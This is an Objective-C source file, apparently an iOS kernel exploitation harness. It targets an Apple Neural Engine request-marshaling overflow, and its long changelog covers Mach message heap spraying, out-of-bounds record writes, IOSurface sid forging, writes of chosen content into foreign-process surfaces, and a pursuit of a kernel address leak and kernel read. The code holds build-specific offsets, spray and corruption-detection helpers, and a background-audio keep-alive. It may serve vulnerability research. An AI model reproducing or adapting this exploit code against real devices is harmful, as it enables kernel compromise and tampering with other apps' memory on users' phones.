// P044AksKaslrReach.m
// v27 — v25 engine + port-kind payload diff + fingerprint_scan + guarded control recv.
//
// Ledger (churn-conditioned, device-verified):
//   v20 mixed   -> HIT, HIT
//   v21 tail    -> 0/0/0 (ordering poison)
//   v22 mixed   -> HIT (2045), HIT (2046)
//   v23 tail-8  -> 0s — root-caused: corrupted complex kmsgs are REJECTED by
//     the kernel on recv and our scanner silently dropped them. The signal
//     was being discarded, not absent.
//
// v24 changes:
//   1. scanVictims port-kind branch: recv errors other than timeout/invalid
//      = KERNEL REJECTED CORRUPTED DESCRIPTORS = conversion signal.
//   2. Watcher thread: continuous recv over queued drains for 45s after
//      fire (delayed landings: +27s/+52s/+12min/cross-zone all witnessed).
//   3. Events recorded under a mutex: inline diff, port rejection signal,
//      drain corruption — printed at verdict.
//
// v25 additions (engine body unchanged):
//   A. 96 NEON witnesses (V0..V31 magic, ALU spin). Scan via
//      thread_suspend + thread_get_state(ARM_NEON_STATE64) before fire,
//      t+0, every 5s in the watch window, and at end.
//   B. Control recv of ONE port-kind victim before fire (benign baseline).
//   C. recv_msg_sz: on TOO_LARGE copy msgh_size out. Inline rejections
//      (kind 4) no longer silent. Prediction status logged; if prediction
//      fails, say whether OOB signals are already present.
//
// v27 deltas (engine body unchanged):
//   D1 recv_msg_sz(port,payload,waitMs,corruptSize,expectSize): flag ONLY on
//      msgh_size != expectSize (-> MACH_RCV_TOO_LARGE + *corruptSize).
//      recv_msg stays a thin wrapper (expectSize=0). Call sites typed:
//      scanVictims inline->P044_EXPECT_INLINE, scanVictims port-kind->
//      P044_EXPECT_PORTK, watcher drain->P044_EXPECT_INLINE, controlRecv->
//      P044_EXPECT_PORTK.
//   D2 PORT-KIND PAYLOAD DIFF: on SUCCESS the body word must == 2 and the pad
//      [0x1c, sizeof(port_msg_t)-sizeof(mach_msg_header_t)) must == 0; a HIT
//      fires only on a diff (benign clean = NOT a hit). Non-timeout rejection
//      -> PORT-KIND SIGNAL + hits++. Inline size deviation counts hits +
//      ev_push(4,...).
//   D3 fingerprint_scan helper, invoked on every HIT.
//   D4 P044_CONTROL_RECV=0; PHASE 4f guarded; enabled path picks a mid-array
//      port-kind victim (first i >= PAIR_COUNT/2 with kind==1), real buffer,
//      re-sends after, leaves done=0.
//   D5 prediction FAILED logged EXPECTED; success logged "ok (UNEXPECTED with
//      addchain — check model)"; verdict FLAG only when prediction OK while
//      the model name contains "addchain" (v60: runtime name via
//      p044_model_name() — passthrough re-bases the FLAG on the lane oracles).
//   D6 model-name guard after findCoreMLModelURL (log, no abort).
//   D7 banner: BUILD v27 + NEON_WITNESS_COUNT / PORT_VICTIM_EVERY /
//      P044_CONTROL_RECV.
// Retained: churn seed, mixed layout + last-8 tail, send_msg / send_port_msg
//   / fill_payload / kptr_scan / hexdump16, drain cleanup, v18 logging.
// recv_msg(port, payload, waitMs) signature and contract unchanged
//   (thin wrapper over recv_msg_sz).
//
// Isolation: one tap per force-quit. PANIC POSSIBLE at fire and at
// port-kind recv (a panic = kernel dereferenced our bytes = evidence).
// No OOL memory descriptors. No syscall 536. NOT hasKread.
//
// v47 — RECORD SID FORGE (102 Chain 1 Step 2). 3072 engine unchanged.
//   E1. TWO models in one process: A = 191in addchain (v61 B1: count=192
//       = exactly in-bounds; v47..v60 used the 254in OOB fire),
//       B = XVRC27_127inmin_1out (the second live request / consumer).
//   E2. Own IOSurface pool staged first (412 creates; last surface =
//       sid_C staged MARK 0x53535353) so forge targets are REAL
//       fetchable sids (p082: kernel sids 1..24 fetch-resolve; p081 F:
//       foreign sid accepted; p083: staging surfaces live per-predict).
//   E3. A's LAST FORGE_COUNT (62) input slots carry the forge sid
//       values (sid field = staged input u32, P080/P075 mechanism):
//       [sid_C, kernel 1..24, own pool...]. The OOB record stream
//       smashes B's request records with OUR sids.
//   E4. B baseline predict pre-spray (yB1); B post-fire predict (yB2).
//       yB2 != yB1 (or a B error) = B consumed smashed records.
//   E5. fingerprint_scan matches the surface u32 against the forge set:
//       *** FORGED-SID *** lines + g_cls_forge_sid counter.
//   E6. Verdict bar adds record_forge: forge_seen>0 = the spilled body
//       carries client-chosen sids (bar half one: body control).
//       Conversion still needs a desc-type forge or a non-fill kptr.
//       NOT hasKread. One tap per force-quit; fresh boot next tap.
//
// v48 — DIRECT-PATH RECORD FORGE (Anvil gate0 PASS: H11ANEIn type=1 opens).
//   F1. Fire is H11ANEIn ProgramSendRequest sel 2 (stIn=0x948, async port,
//       scIn=1), NOT the CoreML predict — three independent proofs the
//       CoreML lane neuters ids[] (v47 run#2, P073 D1 19:24, p083 19:22).
//       Handle from _ANEModel/_ANEClient (compileModel/doLoadModel ->
//       programHandle); DeviceOpen sel0 0x68 + ProgramPrepare sel4 0x38 are
//       logged and the send runs regardless (P059: 0xe00002c2/0xe00002d8
//       are shape/prepare misses, not gates on the data).
//   F2. req948 OURS: totIn=254 @+0x1c (capacity 192, NO bound check),
//       ids[] @+0x20 = forge sids (sid_C head, kernel 1..24, own pool),
//       symbols[] @+0x41c = 0xc0+(i&0x3f), totOut=1 @+0x51c, outId=sid_C.
//       Overflow records 192..253 land as [forge sid][0xcN][1][1] — the
//       exact spilled-record shape with CLIENT-CHOSEN sids.
//   F3. B-sentinel fix: all B inputs 613.0 -> baseline y=613 (v47's 1..127
//       min gave y=1 always, insensitive). Any spilled sid < 613 moves y.
//   F4. HOLE_MODE selects the landing lane per build: 1 = holes punched
//       (freed-ho
//       shape: records persist in the freed element until reuse); 0 = all
//       victims stay live (kmsg-landing lane for desc0.type forge).
//   F5. CoreML 254 predict kept ONLY as fallback when the direct path
//       cannot open; verdict line fire=direct|coreml-fallback.
//   Bars unchanged: conversion = desc_type_forged OR (body_forged AND
//       kptr). record_forge half one = forge_seen>0. NOT hasKread.
//       One tap per force-quit; fresh boot next tap.
//
// v48.1 — _ANEClient REQUEST FIRE (run#1 post-mortem, 22:34 log):
//   Run#1 (v48 raw conn): IOServiceOpen type=1 kr=0 conn=44035 OPEN, handle
//       0x2c3e66dee loaded ok, but DeviceOpen sel0 -> kr=0x5, ProgramPrepare
//       sel4 -> kr=0x5, ProgramSendRequest sel2/19 -> 0xe00002c2, fired=0.
//       ROOT CAUSE: the program handle binds to the _ANEClient
//       sharedConnection that loaded it; a fresh conn has no binding and
//       the UC rejects the send before CheckandPrewire. Raw-IOConnect lane
//       CLOSED on 23F77 from this app.
//   G1. Fire = the Shevchenko PoC transport (39_NEW_POC_CROSSREF test()):
//       _ANERequest built from OUR IOSurface objects via
//       _ANEIOSurfaceObject objectWithIOSurface:, fired through
//       _ANEClient doEvaluateDirectWithModel:options:request:qos:error:
//       on the SAME sharedConnection the model was loaded on.
//   G2. ids[] = OUR request surface sids at request-build time (the
//       neutering was a CoreML/MLModel-predict property — the hand-built
//       request carries our surfaces verbatim). inputIndices = 0..253, so
//       overflow records 192..253 land as [our sid][0xc0+k][1][1].
//   G3. Request surfaces: v56 = 254x 0x4000 inputs (small-geometry test;
//       note 127 proved the marshaling capacity is fixed 192 records, so
//       surface size is the remaining arg-check variable) + 1x 0x4000
//       output, created BEFORE the spray. PoC geometry w=size/4 h=1
//       bpr=size, fill 0x41+(i&0xf). Forge set = exactly the 255 request
//       sids (clean attribution: no kernel-1..24, no pool sids).
//   G4. No fallback re-fire when evaluate executes and returns NO — one
//       fire per tap. CoreML predict only when the _ANE lane can't arm.
//   Everything else (spray/HOLE_MODE/NEON/watcher/reclaim/B-613/bars)
//       unchanged from v48.

#import "P044AksKaslrReach.h"
#import "A14_23F77_LabOffsets.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "LabLearn.h"

#import <Foundation/Foundation.h>
#import <CoreML/CoreML.h>
#import "P151ANEDeviceOpen.h"
#import <AVFoundation/AVAudioEngine.h>
#import <AVFoundation/AVAudioMixerNode.h>
#import <AVFoundation/AVAudioPlayerNode.h>
#import <AVFoundation/AVAudioSession.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach/arm/thread_status.h>
#import <netinet/in.h>
#import <netinet/icmp6.h>
#import <pthread.h>
#import <string.h>
#import <sys/resource.h>
#import <malloc/malloc.h>
#import <sys/socket.h>
#import <sys/sysctl.h>
#import <unistd.h>
/* libproc fns (libproc.h absent from this SDK build): linker-resolved
   from libsystem_kernel/libproc the same as before, just declared here. */
extern int proc_listallpids(void *buffer, int buffersize);
extern int proc_name(int pid, void *buffer, uint32_t buffersize);
#import <stdlib.h>
#import <dlfcn.h>
#import <math.h>
#import <objc/message.h>

#define P044_BUILD @"p044-v78-attributed"

#define INPUT_COUNT 191
/* v73: P034 class. kdata = msgh_size + 0x24. ANE table view is 0x820.
   msgh_size 0x7FC → kdata 0x820. Prior PAYLOAD 0xb80 made inline
   msgh_size 0xb98 / kdata 0xbbc (same 3072 heuristic band, wrong table size).
   iOS 26 kalloc_type may still sequester kmsg vs IOMallocType; this is the
   named size match, not a type-stable proof. Do not remaining-fire 254. */
#define P044_MSG_SIZE 0x7FCu
#define P044_KDATA_SIZE (P044_MSG_SIZE + 0x24u)
#define PAYLOAD_SIZE (P044_MSG_SIZE - 0x18u) /* inline body; hdr 0x18 → msgh 0x7FC */
#define PAIR_COUNT 2048
#define DRAIN_COUNT 2048
#define COREML_MODEL_NAME @"XVRC27_191in_1out_addchain"

/* v61 addchain-191 B1 (Oct-16, note 149): the vehicle is the HAND-WRITTEN
   191-in/1-out MIL (buildInfo source tag 'addchain-191in1out B1', coremlc
   3520.4.1 template-faithful — byte-identical to the 254 template except
   the source tag), carried as a FLAT MIL dir (model.mil/options.plist/
   weights1.bin at bundle root) and compiled ON DEVICE by _ANEModel
   compileModel (v56 MIL-dir lane), so ANECCompile finally sees the
   handwritten addchain. INPUT_COUNT 254->191: count=192 = EXACTLY
   in-bounds for the fixed 192-record kalloc.3072 marshaling object
   (note 127) — records 128..191 clobber the header (program@0x808 <-
   fixed tail 0x0000000100000001, count@0x810 <- record 129's
   compiler-assigned sid) but NOTHING spills past +0xC00. Oracles
   unchanged (OUTPUT-SID lane, census stillness, out-entry scan). The
   question this run answers: does the fire COMPLETE once count is
   in-bounds (vs the 0x2/0x9 reject), and does the scrambled count@0x810
   sid survive ANEC's header rewrite?
   v60 history (Oct-12): passthrough ops at 254in — rejected 0x2/0x9 on
   23F77; the program-complexity vs input-count split went unresolved.
   v61 changes BOTH ops (back to addchain) AND count (191) — confound
   accepted deliberately; note 149 documents why. */
static NSString *g_modelNameOverride = nil;
static NSString *p044_model_name(void) {
    return g_modelNameOverride ?: COREML_MODEL_NAME;
}
static BOOL p044_model_is_addchain(void) {
    return [p044_model_name() rangeOfString:@"addchain"].location != NSNotFound;
}

#define PORT_VICTIM_EVERY 4
#define TAIL_PORTK_COUNT 8
/* v49 desc-tile recon: TAIL port-kind victims carry 8 port descriptors so
   descs 3..8 land INSIDE the ANE record tile (tile starts at body+0x1c =
   exactly after [body][desc1][desc2] in v48.1 dumps). Non-tail port-kind
   victims keep 2 descs = v48.1 control. v73: whole msg is 0x7FC (kdata
   0x820); extra descs come out of the pad. */
#define P044_PORT_DESC_N 8
#define CHURN_BATCH 512
#define CHURN_SETTLE_SEC 1.0
#define WATCH_SECONDS 45.0
#define RECV_WAIT_MS_EMPTY 1
#define RECV_WAIT_MS_WORK 1000
#define RECV_WAIT_MS_CTRL 50
#define EVENT_LOG_MAX 32
#define NEON_WITNESS_COUNT 32

/* v47 record-forge (102 Chain 1 Step 2) */
#define MODEL_B_NAME @"XVRC27_127inmin_1out"
#define FORGE_COUNT 62u
#define FORGE_MAX 1024u
#define N_SURF 412u
#define SURF_MARK 0x53535353u
#define SURF_ZERO 0u

/* v48 direct-path fire (Anvil gate0 pass — P059/P032 shapes, dlsym only).
   Offsets are the 23F77 DirectPath 0x948 inline request (101u cross-ref:
   counts @ +0x1c/+0x51c, ids[] @ +0x20, symbols @ +0x41c, capacity 192). */
#define ANE_SEL_DEVICE_OPEN 0u
#define ANE_SEL_PROGRAM_SEND 2u
#define ANE_SEL_PROGRAM_PREPARE 4u
#define ANE_SEL_PROGRAM_SEND_ASYNC 19u
#define ANE_DEVICEINFO_SIZE 0x68u
#define ANE_PREPARE_SIZE 0x38u
#define ANE_SEND_SIZE 0x948u
#define ANE_SEND_OUT_SIZE 0x28u
#define ANE_REQ_OFF_HANDLE 0x00u
#define ANE_REQ_OFF_PROCID 0x18u
#define ANE_REQ_OFF_TOTIN 0x1cu
#define ANE_REQ_OFF_IN_IDS 0x20u
#define ANE_REQ_OFF_IN_SYMS 0x41cu
#define ANE_REQ_OFF_TOTOUT 0x51cu
#define ANE_REQ_OFF_OUT_IDS 0x52cu
#define ANE_REQ_OFF_EVENTS 0x930u
#define ANE_TOTIN 191u
#define P044_HOLE_MODE 0 /* v70/v71: live-kmsg neighbor for 1-record OOB (REQ_IN=192 → 193 records). 1 = freed-hole (CLOSED); 2 = contiguous-run (DEAD per 101ae) */
#define P044_B_IN 127u /* v71 Direct B: 127 in + 1 out = 128 records. MemoryMap count gate is >0x80; 128 is consumed. */
#define P044_HOLE_RUN_LO 1024u /* v48.2: free pairs [LO..HI) hole+victim — adjacent elements */
#define P044_HOLE_RUN_HI 1536u
#define P044_RECLAIM_SURF 8u

#define P044_CONTROL_RECV 0
#define P044_EXPECT_INLINE P044_MSG_SIZE
#define P044_EXPECT_PORTK sizeof(port_msg_t)

#ifndef ARM_NEON_STATE64
#define ARM_NEON_STATE64 17
#endif

typedef struct {
    mach_port_t hole;
    mach_port_t victim;
    int kind;
    int descN;                /* 2 = v48.1 control, 8 = v49 probe (descs in tile) */
    int done;
} pair_t;

typedef struct {
    mach_msg_header_t hdr;
    uint8_t bytes[];
} inline_msg_t;

/* complex msg sized to P044_MSG_SIZE (0x7FC) so kdata = 0x820, same as
   the CheckandPrewire IOMallocType table (P034 / pack 40). v49 desc-tile
   (descs 3..8 in the record window) is kept; desc_type_forged from
   {sid,0xcN,1,1} is not formable (note 118). */
typedef struct {
    mach_msg_header_t hdr;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t desc[P044_PORT_DESC_N];
    uint8_t pad[P044_MSG_SIZE - 0x18u - 0x4u - (P044_PORT_DESC_N * 12u)];
} port_msg_t;
_Static_assert(P044_KDATA_SIZE == 0x820u, "kdata must match ANE table view 0x820");
_Static_assert(PAYLOAD_SIZE == 0x7E4u, "inline body = 0x7FC - 0x18");
_Static_assert(sizeof(port_msg_t) == P044_MSG_SIZE, "port-kind msgh_size must be 0x7FC");

typedef struct {
    int kind;                 /* 0 inline-hit 1 port-signal 2 drain-inline 3 drain-signal 4 inline-rejection 5 portkind-hit */
    uint32_t idx;
    kern_return_t kr;
    uint32_t corruptSize;
    uint8_t body[PAYLOAD_SIZE];
} ev_t;

static ev_t g_events[EVENT_LOG_MAX];
static int g_evCount = 0;
static int g_evTotal = 0;
static pthread_mutex_t g_evLock = PTHREAD_MUTEX_INITIALIZER;

static void ev_push(int kind, uint32_t idx, kern_return_t kr, const uint8_t *body,
                    uint32_t corruptSize) {
    pthread_mutex_lock(&g_evLock);
    g_evTotal++;
    if (g_evCount < EVENT_LOG_MAX) {
        ev_t *e = &g_events[g_evCount];
        e->kind = kind;
        e->idx = idx;
        e->kr = kr;
        e->corruptSize = corruptSize;
        if (body) {
            memcpy(e->body, body, PAYLOAD_SIZE);
        } else {
            memset(e->body, 0, PAYLOAD_SIZE);
        }
        g_evCount++;
    }
    pthread_mutex_unlock(&g_evLock);
}

#pragma mark - Logging (v18 contract: whole-buffer rewrite)

static void p044_write_log(NSString *out) {
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *path = [docs stringByAppendingPathComponent:@"p044_aks_kaslr_reach_log.txt"];
    int fd = open(path.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) {
        const char *s = out.UTF8String;
        if (s) write(fd, s, strlen(s));
        fcntl(fd, F_FULLFSYNC);
        close(fd);
    }
}

/* v62: POSIX bin sidecar writer (pulled via the house_arrest file lane).
   O_TRUNC whole-file rewrite, F_FULLFSYNC — same durability contract as
   p044_write_log. Used for census forensics + file-target pre-fire dump. */
static void p044_write_bin(NSString *name, const uint8_t *bytes, size_t len) {
    if (!name || !bytes || !len) return;
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *path = [docs stringByAppendingPathComponent:name];
    int fd = open(path.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) {
        size_t off = 0;
        while (off < len) {
            ssize_t w = write(fd, bytes + off, len - off);
            if (w <= 0) break;
            off += (size_t)w;
        }
        fcntl(fd, F_FULLFSYNC);
        close(fd);
    }
}

/* v69: one-line Documents file (sid publish). Same durability as the log. */
static void p044_write_text(NSString *name, NSString *text) {
    if (!name || !text) return;
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *path = [docs stringByAppendingPathComponent:name];
    int fd = open(path.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd >= 0) {
        const char *s = text.UTF8String;
        if (s) write(fd, s, strlen(s));
        fcntl(fd, F_FULLFSYNC);
        close(fd);
    }
}

#pragma mark - Payload / port / message helpers

static void fill_payload(uint8_t *p, uint32_t index, uint32_t role) {
    for (size_t i = 0; i < PAYLOAD_SIZE; i++) {
        p[i] = (uint8_t)(0xa5u ^ (uint8_t)(index * 17u) ^
                         (uint8_t)(role * 0x31u) ^ (uint8_t)(i * 13u));
    }
    uint64_t magic = role ? 0x5649435458563237ULL : 0x484f4c4558563237ULL;
    uint64_t marker = 0x4141414141414141ULL;
    uint64_t len = PAYLOAD_SIZE;
    memcpy(p + 0x00, &magic, sizeof(magic));
    memcpy(p + 0x08, &index, sizeof(index));
    memcpy(p + 0x0c, &role, sizeof(role));
    memcpy(p + 0x10, &len, sizeof(len));
    memcpy(p + 0x18, &marker, sizeof(marker));
}

static mach_port_t make_port(void) {
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) return MACH_PORT_NULL;
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        mach_port_destroy(mach_task_self(), port);
        return MACH_PORT_NULL;
    }
    return port;
}

static void send_msg(mach_port_t port, uint32_t index, uint32_t role) {
    size_t msg_size = sizeof(inline_msg_t) + PAYLOAD_SIZE;
    inline_msg_t *msg = calloc(1, msg_size);
    if (!msg) return;

    msg->hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    msg->hdr.msgh_size = (mach_msg_size_t)msg_size;
    msg->hdr.msgh_remote_port = port;
    msg->hdr.msgh_id = (mach_msg_id_t)(0x58560000u | ((role & 0xffu) << 8) | (index & 0xffu));
    fill_payload(msg->bytes, index, role);

    mach_msg(&msg->hdr, MACH_SEND_MSG, (mach_msg_size_t)msg_size, 0, MACH_PORT_NULL, 0, MACH_PORT_NULL);
    free(msg);
}

static void send_port_msg(mach_port_t port, uint32_t index, int ndesc) {
    size_t msg_size = sizeof(port_msg_t);
    port_msg_t *msg = calloc(1, msg_size);
    if (!msg) return;

    msg->hdr.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) |
                         MACH_MSGH_BITS_COMPLEX;
    msg->hdr.msgh_size = (mach_msg_size_t)msg_size;
    msg->hdr.msgh_remote_port = port;
    msg->hdr.msgh_id = (mach_msg_id_t)(0x58570000u | (index & 0xffu));
    msg->body.msgh_descriptor_count = (natural_t)ndesc;
    for (int k = 0; k < ndesc && k < P044_PORT_DESC_N; k++) {
        msg->desc[k].name = make_port();
        msg->desc[k].disposition = MACH_MSG_TYPE_COPY_SEND;
        msg->desc[k].type = MACH_MSG_PORT_DESCRIPTOR;
    }

    mach_msg(&msg->hdr, MACH_SEND_MSG, (mach_msg_size_t)msg_size, 0, MACH_PORT_NULL, 0, MACH_PORT_NULL);
    /* the send took its own refs (COPY_SEND); release the caller copies */
    for (int k = 0; k < ndesc && k < P044_PORT_DESC_N; k++) {
        if (msg->desc[k].name) mach_port_destroy(mach_task_self(), msg->desc[k].name);
    }
    free(msg);
}

/* v27 D1: flag ONLY when msgh_size != expectSize. expectSize=0 => never flag
   (recv_msg thin-wrapper path). TOO_LARGE captures the kernel-written
   msgh_size into *corruptSize. */
static kern_return_t recv_msg_sz(mach_port_t port, uint8_t *payload, uint32_t waitMs,
                                 uint32_t *corruptSize, mach_msg_size_t expectSize) {
    size_t msg_size = sizeof(inline_msg_t) + PAYLOAD_SIZE + sizeof(mach_msg_max_trailer_t) + 0x100;
    inline_msg_t *msg = calloc(1, msg_size);
    if (!msg) return MACH_MSG_SIZE_MAX;
    if (corruptSize) *corruptSize = 0;

    kern_return_t kr = mach_msg(&msg->hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                (mach_msg_size_t)msg_size, port, waitMs, MACH_PORT_NULL);
    if (kr == MACH_MSG_SUCCESS) {
        if (expectSize && msg->hdr.msgh_size != expectSize) {
            if (corruptSize) *corruptSize = msg->hdr.msgh_size;
            kr = MACH_RCV_TOO_LARGE;
        } else if (payload) {
            memcpy(payload, msg->bytes, PAYLOAD_SIZE);
        }
    } else if (kr == MACH_RCV_TOO_LARGE) {
        if (corruptSize) *corruptSize = msg->hdr.msgh_size;
    }
    free(msg);
    return kr;
}

static kern_return_t recv_msg(mach_port_t port, uint8_t *payload, uint32_t waitMs) {
    return recv_msg_sz(port, payload, waitMs, NULL, 0);
}

static void hexdump16(uint8_t *buf, size_t start, NSMutableString *out) {
    size_t base = start & ~(size_t)0xf;
    for (size_t off = base; off < base + 0x40 && off < PAYLOAD_SIZE; off += 0x10) {
        [out appendFormat:@"    %04zx:", off];
        for (size_t k = 0; k < 0x10 && off + k < PAYLOAD_SIZE; k++) {
            [out appendFormat:@" %02x", buf[off + k]];
        }
        [out appendString:@"\n"];
    }
}

static int g_cls_fp;
static int g_cls_kptr;
static int g_cls_kptr_tail;
static int g_cls_body_forged;
static int g_cls_desc_forged;
static int g_cls_reject;
static int g_cls_desc_reject; /* v49: 8-desc probe victim rejected at copyout = record bytes forged desc dispositions */
static int g_cls_forge_sid;
static int g_cls_out_entry;  /* v50: A's OUTPUT entry {outSid, 0xfe, flags} seen in a spilled table */

/* v47 record-forge state */
static uint32_t g_forgeSids[FORGE_MAX];
static uint32_t g_forgeCount;
static uint32_t g_p044_outSid; /* v50: the request's OUTPUT surface sid (entry 254 = 0xfe) */
static double g_yB1;
static double g_yB2;
static double g_yBc;           /* v50: concurrent-B predict (t-1ms consume-forge window) */
static CFTypeRef g_surfs[1024];
/* 2026-11-28 fix (the 14:14/14:19 CFEqual/CFRelease SIGSEGV pair): the sid
   table -- the alias scans compare SIDS, never CF-deref g_surfs entries
   (a poisoned entry can no longer fault the scan). Filled at staging time
   when every entry is guaranteed live. */
static uint32_t g_surfSids[1024];
static uint32_t g_nSurf;

/* 2026-12-04 THE RELEASE GUARD + THE SLOT AUDIT.
   Five app crashes (11-27 .. 12-01, two call classes: CFRelease from +tap,
   swift RefCounts from SwiftUI) all dereference ONE PAST a normally aligned
   heap address. The 12-01 20:11 crash (iPhone 17, P186 -> P044, the tap
   that landed the 129-byte write) died with x19=319 x25=297 -- the shape
   of `released` and `i` in the surface release loop below -- so a slot in
   g_surfs[] most likely held (object + 1). Not proven: the 12-01 binary is
   not on file, so the offset was never matched. This does NOT heal it.
   It names it:
     - P044_RELEASE: a non-object (not 16-aligned, or not a malloc block)
       is logged with its source line + 32 bytes of the block it points
       into, then skipped (leaked, never dereferenced).
     - p044_slot_audit: every live slot checked at three points, so the log
       says WHEN the slot went bad (staging / the fire window / late). */
static void p044_guard_sidecar(const char *ln)
{
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    if (!docs) return;
    NSString *path = [docs stringByAppendingPathComponent:@"p044_release_guard.txt"];
    int fd = open(path.fileSystemRepresentation, O_CREAT | O_WRONLY | O_APPEND, 0644);
    if (fd < 0) return;
    size_t off = 0, len = strlen(ln);
    while (off < len) {
        ssize_t w = write(fd, ln + off, len - off);
        if (w <= 0) break;
        off += (size_t)w;
    }
    fcntl(fd, F_FULLFSYNC);
    close(fd);
}

static void p044_release_guard(int line, CFTypeRef p)
{
    uintptr_t u = (uintptr_t)p, base = u & ~(uintptr_t)15;
    size_t sz = malloc_size((void *)base);
    unsigned long long q[4] = {0, 0, 0, 0};
    if (sz >= 32) memcpy(q, (const void *)base, 32);
    char ln[640];
    snprintf(ln, sizeof ln,
             "%s [release-guard] LINE %d ptr=0x%016llx (align+0x%llx) base=0x%016llx "
             "malloc_size=%zu q0=0x%016llx q1=0x%016llx q2=0x%016llx q3=0x%016llx "
             "-- SKIPPED (not released, not dereferenced)\n",
             [[NSString stringWithFormat:@"%@", LabLocalMilitaryNow() ?: @"?"] UTF8String],
             line, (unsigned long long)u, (unsigned long long)(u & 15),
             (unsigned long long)base, sz, q[0], q[1], q[2], q[3]);
    p044_guard_sidecar(ln);
}

#define P044_RELEASE(p) do { CFTypeRef _p044r = (CFTypeRef)(p); \
    if (_p044r && !((uintptr_t)_p044r >> 63) &&   /* tagged = valid object */ \
                   (((uintptr_t)_p044r & 15) || \
                    !malloc_size((void *)((uintptr_t)_p044r & ~(uintptr_t)15)))) \
        p044_release_guard(__LINE__, _p044r); \
    else CFRelease(_p044r); } while (0)

static void p044_slot_audit(NSMutableString *out, const char *tag)
{
    uint32_t bad = 0, live = 0;
    for (uint32_t i = 0; i < g_nSurf; i++) {
        CFTypeRef p = g_surfs[i];
        if (!p) continue;
        live++;
        uintptr_t u = (uintptr_t)p;
        if (!(u >> 63) && ((u & 15) || !malloc_size((void *)u))) {
            [out appendFormat:@"  [slot-audit:%s] BAD slot=%u sid=%u ptr=0x%016llx "
                             @"(align+0x%llx) prev=0x%016llx next=0x%016llx\n",
                tag, i, g_surfSids[i], (unsigned long long)u,
                (unsigned long long)(u & 15),
                i ? (unsigned long long)(uintptr_t)g_surfs[i - 1] : 0ULL,
                (i + 1 < 1024u) ? (unsigned long long)(uintptr_t)g_surfs[i + 1] : 0ULL];
            bad++;
        }
    }
    [out appendFormat:@"  [slot-audit:%s] slots=%u live=%u bad=%u%@\n",
        tag, g_nSurf, live, bad, bad ? @" *** A SLOT NO LONGER HOLDS AN OBJECT ***" : @""];
}
static int g_cls_readback;

/* v52: OUTPUT-SID LANE state. Census proved IOSurfaceLookup resolves
   FOREIGN-process surfaces by global id (383 hits, ALL 16384 B = exactly
   A's expected output size). We bind a foreign sid as the request's OUTPUT:
   the consumer resolves it, validates size (match) + symbol, maps it, and
   the ANE writes the inference result into the foreign surface. */
static uint32_t g_foreignOutSid;   /* census-chosen foreign target (0 = old path) */
static uint32_t g_foreignUsePre;   /* IOSurfaceGetUseCount pre-fire */
static uint32_t g_foreignUsePost;
static uint8_t  g_foreignSnap[0x4000]; /* v59: FULL 0x4000 content snapshot pre-fire (was 64B) */
static int      g_foreignSnapValid;
static int      g_foreignDiff;     /* bytes changed post-fire (full 0x4000) */
static int      g_foreignLockRc;   /* lock rc of the post-fire read */
static double   g_expectedSum;     /* v59: CoreML-lane expected sum, for output-match scan */

/* v62 file-driven overrides (app Documents, consumed on read — one file =
   one deliberate fire, same contract as p044_req_in.txt):
   p044_target.txt  — decimal IOSurfaceGetID of the target surface (the
                      LC-guest loop hands us its own GetID here);
   p044_fill.txt    — hex u16 fp16 tile (e.g. 4141); every staged A input is
                      tile-filled so the min model's output = exactly this
                      u16 written at the target base (chosen-content write). */
static uint32_t p044TargetSidOverride;
static int      p044FillTileValid;
static uint16_t p044FillTile;
/* v63 per-input tile pattern (copyout model): p044_fill.txt may be a comma
   list of up to 127 hex u16 tiles — input i tiled with pattern[i] so the
   XVRC27_127in_copyout output = the chosen 512-byte pattern at the target.
   Single value => uniform (v62 behavior). 0 count => default byte fill. */
static uint16_t p044FillPattern[127];
static int      p044FillPatternCount;

/* v62 GUEST-HOLD state (session-persistent — deliberately NOT reset by
   cls_reset; the guest app must hold its magic surface alive across taps
   while backgrounded. Dies only with the process. */
static CFTypeRef g_guestHold;
static uint32_t  g_guestHoldSid;
static uint16_t  g_guestHoldTile;
static int       g_guestPreValid;
static int       g_guestHoldANE; /* v64: guest ANE-hold — hold the request
   OUTPUT surface (consumer-mapped, shared-registry candidate) instead of
   a plain task-owned tile (round-1 control, note 166: plain holds do NOT
   resolve cross-process; ANE-mapped is the open class) */
/* v68 keep-alive (own background-audio keep-alive shape). v67's
   AVAudioPlayer on a 1 s WAV froze at playhead=0.9s / wall=249.9s —
   the file queue died at the first loop during the app switch, so the
   background-audio assertion never stuck and the guest suspended.
   An AVAudioEngine IO callback is what actually holds the process. */
static AVAudioEngine *g_guestAudioEngine = nil;
static AVAudioPlayerNode *g_guestAudioPlayer = nil;
static AVAudioPCMBuffer *g_guestAudioBuf = nil;
static AVAudioFormat *g_guestAudioFmt = nil;
static NSTimer *g_guestAudioTimer = nil;
static id g_guestAudioObsInt = nil;
static id g_guestAudioObsReset = nil;
static int g_guestAudioWanted = 0;
static double g_guestAudioStartT = 0;
static double g_guestAudioPrevTickT = 0; /* wall of the previous health tick.
   The suspension oracle is the MAX gap between ticks (plus the gap from
   the last tick to the observe tap). A suspended process cannot fire the
   timer, so that gap grows for the whole background window. One tick on
   resume cannot hide it. */
static double g_guestAudioMaxGap = 0;
